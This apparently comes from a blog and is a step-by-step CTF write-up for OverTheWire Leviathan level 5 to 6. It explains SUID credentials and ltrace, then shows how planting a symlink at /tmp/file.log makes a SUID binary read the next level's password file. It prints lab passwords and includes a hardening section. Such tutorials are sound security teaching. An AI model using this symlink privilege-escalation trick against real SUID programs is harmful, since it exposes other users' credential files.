---
title: "OverTheWire Leviathan — Level 5 → 6"
description: "A step by step tutorial for OverTheWire Leviathan Level 5 → 6."
pubDate: "2023-12-17"
slug: "overTheWire-Leviathan-Level-5-to-6"
category: "Linux"
series: "leviathan"
seriesOrder: 6
difficulty: "Beginner"
tags: ["overthewire", "linux", "priv-esc", "suid", "race-condition", "ssh"]
officialUrl: "https://overthewire.org/wargames/leviathan/leviathan6.html"
comments: true
readingTime: 6
---

---

## Login

Log in as **leviathan5** using the password from Level 4 → 5.

```bash
ssh leviathan5@leviathan.labs.overthewire.org -p 2223
# password: 0dyxT7F4QD
```

> Why? Each Leviathan level is a different UNIX user. To solve 5 → 6, you must be `leviathan5`.

---

## Task

There’s a **SUID binary** in `leviathan5`’s home. Use it to obtain the password for **leviathan6**.

---

## A little bit of Theory

### Process Credentials & SUID Execution
Every Linux process tracks several user IDs in its kernel credential struct (`cred`): the **real UID (`ruid`)** of the user who launched it, the **effective UID (`euid`)** used for permission checks, and the **saved set-user-ID (`suid`)**. Normally, `euid` equals `ruid`. When an ELF binary carries the **SUID** bit (`04000`, shown as `s` in `-r-sr-x---`), `execve(2)` sets `euid` and `suid` to the file's owner—here `leviathan6`—while keeping `ruid` as `leviathan5`. Because the Virtual File System (VFS) checks `euid` during `openat(2)`, the running process can read files owned by `leviathan6` that your shell cannot. (Note that the Linux kernel ignores the SUID bit on `#!` interpreted scripts to prevent race conditions before the interpreter reads the script.)

### Library Tracing (`ltrace`) vs. `strace` — and the `ptrace` Trap
* **`ltrace`** attaches to a process via `ptrace(2)` and intercepts calls to dynamically linked shared libraries (like `libc.so.6`) as they pass through the ELF Procedure Linkage Table (**PLT**). That makes it ideal for spotting high-level C I/O such as `fopen`, `fgets`, and `puts` along with their string arguments and return values.
* **`strace`** operates one layer lower, logging raw kernel system calls (`openat`, `read`, `write`).
* **Crucial `ptrace` caveat:** Whenever a binary is traced by `ltrace`, `strace`, or `gdb`, the kernel sets `AT_SECURE` and **disables SUID privilege elevation**. Under `ltrace`, `./leviathan5` runs with `euid = leviathan5`, not `leviathan6`. That is fine for discovering *which* file path the binary requests, but it means `ltrace` cannot read a `leviathan6`-only secret on your behalf.

### VFS Path Resolution & Symlink Attacks
When a program opens a hardcoded path in a world-writable directory like `/tmp/file.log` without `O_NOFOLLOW`, the VFS walks `/`, `tmp`, and `file.log`, sees an `S_IFLNK` symbolic link created with `ln -s`, and transparently resolves the target path under the process's elevated `euid`:

```
Shell (ruid=leviathan5, euid=leviathan5)
   │  execve("./leviathan5")  [mode -r-sr-x---, owner leviathan6]
   ▼
Process (ruid=leviathan5, euid=leviathan6)
   │  fopen("/tmp/file.log", "r") ──► openat(AT_FDCWD, "/tmp/file.log", O_RDONLY)
   ▼
VFS follows symlink /tmp/file.log ──► /etc/leviathan_pass/leviathan6
   │  Permission check uses euid=leviathan6 ──► ALLOWED
   ▼
File contents read and written to stdout
```

**Further reading:**

* <a href="https://en.wikipedia.org/wiki/Setuid" target="_blank" rel="noopener">setuid — overview</a>
* <a href="https://man7.org/linux/man-pages/man1/ltrace.1.html" target="_blank" rel="noopener">ltrace(1) — Linux manpage</a>
* <a href="https://man7.org/linux/man-pages/man1/ln.1.html" target="_blank" rel="noopener">ln(1) — hard & symbolic links</a>
* <a href="https://en.wikipedia.org/wiki/Symlink_race" target="_blank" rel="noopener">Symlink attacks (TOCTOU)</a>

---

## Solution

1. **List the directory**

   ```bash
   ls -la
   ```

   *Why?* Confirm the presence and ownership/permissions of the SUID binary. Notice the permissions `-r-sr-x---` (`04550`): `leviathan6` owns the file, the `leviathan5` group gets read and execute (`r-x`), others have no access (`---`), and the lowercase `s` confirms both the user execute bit and the `setuid` bit are set.

   Example:

   ```
   -r-sr-x--- 1 leviathan6 leviathan5 7560 Aug 26  2019 leviathan5
   ```

   ![inspect](/assets/images/leviathan/level-5-to-6/inspect.jpg)

2. **Run it once**

   ```bash
   ./leviathan5
   ```

   *Why?* See baseline behavior without any arguments. The binary immediately checks for a fixed path inside `/tmp` and exits with a message when it is absent, telling us it expects data from the filesystem rather than `argv` or `stdin`. It prints:

   ```
   Cannot find /tmp/file.log
   ```

   ![run](/assets/images/leviathan/level-5-to-6/run.jpg)

3. **Trace the file access with `ltrace`**

   ```bash
   ltrace ./leviathan5
   ```

   *Why?* Learn *which* library calls the binary makes and what arguments it passes. Remember that `ltrace` suppresses SUID elevation via `ptrace`, which is harmless here because we only need to observe the requested path.

   Output snippet:

   ```
   fopen("/tmp/file.log", "r") = 0
   puts("Cannot find /tmp/file.log")
   ```

   → It tries to **read** `/tmp/file.log` (`fopen` returns `0` / `NULL` when the path does not exist, triggering `puts` on the error string). Because `/tmp` is world-writable, if we control `/tmp/file.log`, we control what the binary reads.

   ![ltrace](/assets/images/leviathan/level-5-to-6/ltrace.jpg)

4. **Create the path it expects**

   ```bash
   touch /tmp/file.log
   ./leviathan5
   ```

   *Why?* With a real regular file present, `fopen` succeeds and returns a non-null `FILE *` stream, confirming the binary reads the file and echoes its contents directly to `stdout` without validating headers or formatting. Because the file is empty, you’ll see no output—so let’s replace it with a symlink.

   ![touch](/assets/images/leviathan/level-5-to-6/touch.jpg)

5. **Exploit: point `/tmp/file.log` at the real password**

   ```bash
   rm -f /tmp/file.log
   ln -s /etc/leviathan_pass/leviathan6 /tmp/file.log
   ./leviathan5
   ```

   *Why?* Removing `/tmp/file.log` first is necessary because `ln -s` refuses to overwrite an existing regular file. Now, running `./leviathan5` **directly** (outside `ltrace`) lets the kernel grant `euid = leviathan6`, so the binary reads **`/etc/leviathan_pass/leviathan6`** through the path it trusts.

   You should see the password printed:

   ```
   szo7HDB88w
   ```

   ![decrypt](/assets/images/leviathan/level-5-to-6/decrypt.jpg)

---

## Password

```
szo7HDB88w
```

---

## Companion Inspection: Static Checks Before Running `ltrace`

Because `leviathan5` grants group `leviathan5` read permission (`r-x`), you do not even have to execute it to spot the hardcoded path:

* **`strings ./leviathan5`** extracts printable ASCII sequences from `.rodata`, surfacing strings such as `/tmp/file.log` and `Cannot find /tmp/file.log` without touching `ptrace` or triggering any side effects.
* **`readelf -s ./leviathan5`** lists the dynamic symbol table (`.dynsym`), showing imported `libc` functions like `fopen` and `puts` before you run a trace.
* **`strace ./leviathan5`** is the syscall-level backup if a binary calls `openat(2)` directly instead of going through `libc`'s buffered `fopen` wrapper.

---

## Troubleshooting

* **“Cannot find /tmp/file.log” even after `touch`?** Ensure the path is exactly `/tmp/file.log` (not `~/tmp/file.log`).
* **Symlink didn’t work?** Make sure you removed the old file first: `rm -f /tmp/file.log` before `ln -s ...`.
* **`ltrace ./leviathan5` fails after creating the symlink?** That is expected: `ptrace` drops SUID privileges (`euid` stays `leviathan5`), so `fopen` receives `EACCES` on `/etc/leviathan_pass/leviathan6`. Run `./leviathan5` directly without `ltrace` or `strace` to test the symlink.
* **Cannot remove `/tmp/file.log`?** `/tmp` has the sticky bit set (`drwxrwxrwt`), meaning only the file owner or `root` can unlink an entry in `/tmp`. If another user already created `/tmp/file.log`, you cannot replace it.
* **No output after symlink?** Check that the target exists and is readable by the SUID owner: `ls -l /etc/leviathan_pass/leviathan6`.

---

## Hardening Note: How Modern Linux & Safe C Prevent This

This vulnerability class is a textbook **untrusted-path / symlink attack** (often paired with **TOCTOU** race conditions when programs check a path with `access()` or `stat()` before calling `fopen()`). Modern systems eliminate it at three layers:

1. **Kernel symlink protection (`fs.protected_symlinks = 1`):** Enabled by default on modern Linux distributions, this sysctl blocks the kernel from following a symlink inside a world-writable sticky directory (like `/tmp`) unless the symlink's owner matches either the directory owner or the follower's `euid`. Even if legacy code calls `fopen("/tmp/file.log", "r")`, `openat` fails with `EACCES` when `leviathan6` tries to follow a symlink planted by `leviathan5`.
2. **Safe file-opening APIs in C:** Instead of trusting predictable names in `/tmp`, secure code stores runtime state in a private `0700` directory owned by the service account or generates unique files with `mkstemp(3)` (`O_EXCL | O_CREAT` with `0600` permissions). When opening an existing path, using `open(path, O_RDONLY | O_NOFOLLOW)` rejects symlinks at the syscall boundary, and checking the open file descriptor with `fstat()` before calling `fdopen()` avoids TOCTOU races.
3. **Privilege separation:** SUID binaries should drop `euid` via `seteuid(getuid())` before opening any path influenced by unprivileged users—or avoid SUID entirely in favor of scoped capabilities or a dedicated daemon.

---

## Copy-paste quick run

```bash
ssh leviathan5@leviathan.labs.overthewire.org -p 2223
# password: 0dyxT7F4QD

cd ~
ls -la
./leviathan5            # → Cannot find /tmp/file.log
ltrace ./leviathan5     # → fopen("/tmp/file.log","r")

rm -f /tmp/file.log
ln -s /etc/leviathan_pass/leviathan6 /tmp/file.log
./leviathan5            # → szo7HDB88w

ssh leviathan6@leviathan.labs.overthewire.org -p 2223
# password: szo7HDB88w
```

---

**Congrats 🎉** Classic **symlink trick** against a SUID binary that reads a predictable file in `/tmp`. On to **leviathan6**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
